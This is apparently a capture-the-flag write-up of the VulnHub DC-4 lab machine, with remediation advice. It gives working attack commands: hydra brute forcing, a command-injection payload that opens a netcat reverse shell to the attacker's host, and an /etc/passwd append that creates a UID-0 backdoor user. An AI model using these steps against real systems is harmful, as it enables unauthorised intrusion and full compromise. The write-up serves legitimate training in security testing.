# DC-4

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Medium |
| **Date Solved** | 2026-12-13 |
| **Techniques** | Enumeration, Brute Force, Command Injection, Reverse Shell, Privilege Escalation |
| **Tools** | nmap, hydra, Burp Suite, netcat |

## Summary
## Summary

*DC-4 (VulnHub, by DCAU) is a single-flag Linux box (Debian 9, nginx) with only SSH and HTTP open. The web root is a login for a small admin "command" panel; I brute-force the admin password (happy) with Burp Intruder — hydra chokes on the login's 302 redirect. The panel runs fixed system commands as www-data, but the command is taken from a request parameter, so I tamper it in Burp into a netcat reverse shell. From there it's lateral movement: jim's home has a backup password list that still matches his own SSH password, jim's mailbox leaks charles's password, and charles may run teehee as root via sudo — which I use to append a UID-0 user to /etc/passwd and become root.*

## Target & scope

- **Platform / source:** VulnHub — DC-4 (DCAU) (VirtualBox VM, MAC 08:00:27:F0:F9:0E)
- **Target:** 192.168.56.109 (host-only network)
- **Attacker:** 192.168.56.1 (my host-only adapter — the reverse-shell listener ran here)
- **Exposed services:** SSH 22 (OpenSSH 7.4p1), HTTP 80 (nginx 1.15.10)
- **Goal:** the single flag (in /root)
- **Authorization:** self-hosted lab VM on my own network

## Enumeration

```bash
sudo nmap -sS -sV -p- 192.168.56.109
```

Just two ports: **22** (OpenSSH 7.4p1, Debian 9) and **80** (nginx 1.15.10). The web root is a login form posting to `/index.php`.

## Findings

1. **Weak, unthrottled admin login** — no lockout or rate-limit, so the admin password is brute-forceable.
2. **Command injection via parameter tampering** — the command panel runs the command named in a request parameter, unsanitised → arbitrary OS commands as www-data.
3. **Password backup left on disk** — `/home/jim/backups` holds an old-password list that still matches jim's SSH password.
4. **Credentials leaked in mail** — jim's mailbox contains charles's password in clear.
5. **sudo teehee (NOPASSWD)** — charles can run teehee as root; it writes to any file, so it's an instant root via `/etc/passwd`.

## Exploitation

### 1. Brute-force the admin login

The obvious account is `admin`. I tried hydra first, but the login answers with a **302 redirect** that hydra misreads — with a placeholder failure string it even reported a bogus "valid" pair (aaliyah/test):

```bash
hydra -L names.txt -p test 192.168.56.109 http-post-form "/index.php:username=^USER^&password=^PASS^&wp-submit=Log+In:FAILURE_TEXT" -f
# reported aaliyah/test — a FALSE positive: FAILURE_TEXT isn't the real failure string, and the 302 defeats hydra's detection
```

hydra's `http-post-form` decides hit-vs-miss from a text string in the response body; when the app **redirects** (302) instead of returning that text, hydra can't tell success from failure. So I switched to **Burp Suite Intruder**, where I pick the match condition myself, and brute-forced the password:

```txt
admin : happy
```

### 2. Command panel → reverse shell (parameter tampering)

Logged in, the app is a panel of buttons that each run a fixed command (`ls -l`, `du -h`, etc.) as www-data. The chosen command is sent in the `radio` parameter and executed server-side **without sanitisation** — so I intercept the request in Burp and replace that value with a netcat reverse shell:

```txt
radio=nc+192.168.56.1+4444+-e+/bin/sh&submit=Run
```

- `radio=...` — the panel runs whatever this holds; `nc ... -e /bin/sh` connects back and hands over a shell (`-e` executes the program on connect). The `+` characters are URL-encoded spaces.

Start the listener first, then send the tampered request:

```bash
nc -lnvp 4444
```

A shell connects back as **www-data**. Upgrade it to a real TTY:

```bash
script -qc /bin/bash /dev/null
```

### 3. Lateral move to jim (backup list → SSH)

A quick SUID sweep came up with nothing directly useful:

```bash
find / -perm -4000 -type f 2>/dev/null
```

so I enumerated home directories. `/home/jim/backups` held an old-password list — a ready-made, tailored wordlist. I copied it off and brute-forced jim's SSH login with it:

```bash
hydra -l jim -P old-passwords.bak ssh://192.168.56.109
# [22][ssh] login: jim   password: jibril04
```

An old, backed-up password was still valid — so I su'd (or SSH'd) to **jim**.

### 4. Lateral move to charles (leaked in mail)

Local mail is a classic spot to check. jim's mailbox leaks charles's password:

```txt
# /var/mail/jim
From: Charles <charles@dc-4>
Subject: Holidays
...
Password is:  ^xHhA&hvim0y
```

`su charles` with that password.

## Privilege escalation — sudo teehee → /etc/passwd

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/teehee
```

`teehee` is a clone of `tee` — it writes stdin to a file (and `-a` appends). Run as root, it can append to **any** root-owned file. The cleanest target is `/etc/passwd`: add a second **UID-0** user with a password I control. First generate a crypt hash for the password "1234":

```bash
openssl passwd -1 -salt "tester" "1234"
# $1$tester$5JEg1hdSLvyP2Y8vg8HDb1
```

- `openssl passwd -1` — produce an MD5-crypt hash (the `$1$` format `/etc/passwd` accepts) using the given salt.

Then append a root-equivalent account and switch to it:

```bash
echo 'tester:$1$tester$5JEg1hdSLvyP2Y8vg8HDb1:0:0:root:/root:/bin/bash' | sudo teehee -a /etc/passwd
su tester        # password: 1234
id
# uid=0(root) gid=0(root)
```

- The `/etc/passwd` fields are `name:hash:UID:GID:comment:home:shell` — setting UID and GID to **0** makes `tester` root-equivalent, and the inline hash means no shadow entry is needed.

## Proof / flags

```bash
id
# uid=0(root) gid=0(root)
cat /root/flag.txt
```

## Remediation

- **Harden the login — High.** Add rate-limiting / lockout and MFA; `happy` falls to a quick brute force.
- **Fix the command panel — Critical.** Never pass a user-controlled value to a shell. Map each button to a hard-coded command server-side (an allowlist), and run the web app as a locked-down, unprivileged user.
- **No password backups on disk — High.** `/home/jim/backups` handed over a working wordlist; rotate any password that ends up in a backup — the old one was still live.
- **No credentials in cleartext mail — High.** charles's plaintext password in jim's mailbox was a free lateral move.
- **Remove sudo teehee — Critical.** Granting a file-writing tool via sudo is equivalent to granting root. Keep [GTFOBins](https://gtfobins.github.io/)-listed binaries out of sudoers and apply least privilege.

## Lessons & what I looked up

- **Reliance this box:** Hint used — I leaned on Burp/hydra for the brute force and looked up the teehee privesc.
- **What I had to look up:** the sudo `teehee` → `/etc/passwd` technique; and `openssl passwd -1` for a crypt hash.
- **Biggest learnings:** (1) hydra's `http-post-form` can't handle a login that answers with a 302 redirect — it needs a text failure string, so a placeholder gives false positives; Burp Intruder (you choose the match condition) is the right tool there; (2) a web "run this command" feature that takes the command from a parameter is command injection — tamper it into a reverse shell; (3) always loot home directories and local mail (`/var/mail`) — both the backup list and the leaked password drove the lateral movement; (4) a backup password file doubles as a tailored wordlist; (5) any sudo-allowed binary that can write files (`teehee`/`tee`) is root via `/etc/passwd` — forge the hash with `openssl passwd -1`.
- **Gap to close next:** recognise [GTFOBins](https://gtfobins.github.io/) sudo entries on sight, and wire up the Burp → reverse-shell step faster.

---

Related: Playbook: Web App Recon & Credential Testing · Concept: Shells (Bind, Reverse & Listeners) · hydra · DC-2 (same sudo-binary → root pattern)
